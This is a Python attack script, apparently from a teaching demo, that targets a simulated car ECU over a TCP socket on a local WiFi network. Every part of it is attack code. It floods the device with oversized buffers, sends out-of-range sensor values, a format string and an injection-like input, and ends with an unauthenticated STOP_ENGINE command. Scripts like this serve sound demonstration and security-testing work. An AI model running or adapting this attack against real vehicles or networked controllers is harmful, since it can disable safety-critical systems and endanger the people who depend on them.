"""
╔════════════════════════════════════════════════════════════════╗
║  ATTACK 3: BUFFER OVERFLOW / MALFORMED DATA ATTACK             ║
╚════════════════════════════════════════════════════════════════╝

This attack sends malformed and oversized data to exploit vulnerabilities.
Watch the dashboard show errors progressively!
"""

import socket
import time

ECU_IP = "192.168.4.1"
ECU_PORT = 9999
DELAY = 3  # Seconds between each attack step


def print_banner():
    print("\n" + "=" * 60)
    print("   ATTACK 3: BUFFER OVERFLOW / MALFORMED DATA")
    print("   Target: {}:{}".format(ECU_IP, ECU_PORT))
    print("=" * 60)


def send_command(cmd, timeout=2):
    """Send a command to the ECU"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.connect((ECU_IP, ECU_PORT))
        sock.send((cmd + "\n").encode())
        time.sleep(0.3)
        response = sock.recv(1024).decode().strip()
        sock.close()
        return response
    except socket.timeout:
        return "TIMEOUT"
    except Exception as e:
        return "ERROR"


def run_attack():
    print_banner()

    # Test connection
    print("[*] Testing connection...")
    result = send_command("PING")
    if "PONG" not in result:
        print("[X] Cannot connect! Make sure you're on CAR_ECU_NET WiFi")
        return
    print("[OK] Connected to ECU\n")
    time.sleep(1)

    # Phase 1: Normal command first
    print("=" * 50)
    print("PHASE 1: BASELINE - Normal Command")
    print("=" * 50)
    print("\n[*] Sending normal command first...")
    result = send_command("GET_DATA")
    print("    Response: {}".format(result))
    time.sleep(DELAY)

    # Phase 2: Progressively larger data
    print("\n" + "=" * 50)
    print("PHASE 2: BUFFER OVERFLOW - Increasing Size")
    print("=" * 50)

    sizes = [50, 100, 150, 200, 300, 500]
    for size in sizes:
        payload = "A" * size
        print("\n[OVERFLOW] Sending {} bytes of data...".format(size))
        result = send_command(payload)
        print("           Response: {}".format(result))
        time.sleep(DELAY)

    # Phase 3: Malformed values
    print("\n" + "=" * 50)
    print("PHASE 3: MALFORMED VALUES")
    print("=" * 50)

    malformed = [
        ("SET_RPM:-5000", "Negative RPM"),
        ("SET_SPEED:-100", "Negative Speed"),
        ("SET_TEMP:9999999", "Extreme Temperature"),
        ("SET_FUEL:99999", "Impossible Fuel"),
    ]

    for cmd, desc in malformed:
        print("\n[MALFORMED] {} ({})...".format(desc, cmd))
        result = send_command(cmd)
        print("            Response: {}".format(result))
        print("            >> Watch the gauge turn red! <<")
        time.sleep(DELAY)

    # Phase 4: Special characters
    print("\n" + "=" * 50)
    print("PHASE 4: SPECIAL CHARACTERS")
    print("=" * 50)

    specials = [
        ("%s%s%s%s", "Format String"),
        ("SET_RPM:NaN", "Not a Number"),
        (";;;DROP", "Injection Pattern"),
    ]

    for cmd, desc in specials:
        print("\n[SPECIAL] {} ({})...".format(desc, cmd[:20]))
        result = send_command(cmd)
        print("          Response: {}".format(result))
        print("          >> Check logs for warnings! <<")
        time.sleep(DELAY)

    # Phase 5: Critical - Stop Engine
    print("\n" + "=" * 50)
    print("PHASE 5: CRITICAL - ENGINE SHUTDOWN")
    print("=" * 50)

    print("\n[CRITICAL] Sending STOP_ENGINE command...")
    time.sleep(1)
    result = send_command("STOP_ENGINE")
    print("           Response: {}".format(result))
    print("\n           >> ENGINE SHOULD STOP NOW! <<")
    time.sleep(DELAY)

    # Final
    print("\n" + "=" * 50)
    print("ATTACK COMPLETE!")
    print("=" * 50)
    print("\nFinal ECU state:")
    result = send_command("GET_DATA")
    print("    " + result)
    print("\nThe ECU has been compromised through malformed data!\n")


if __name__ == "__main__":
    input("Press ENTER to start the buffer overflow attack...")
    run_attack()
    input("\nPress ENTER to exit...")
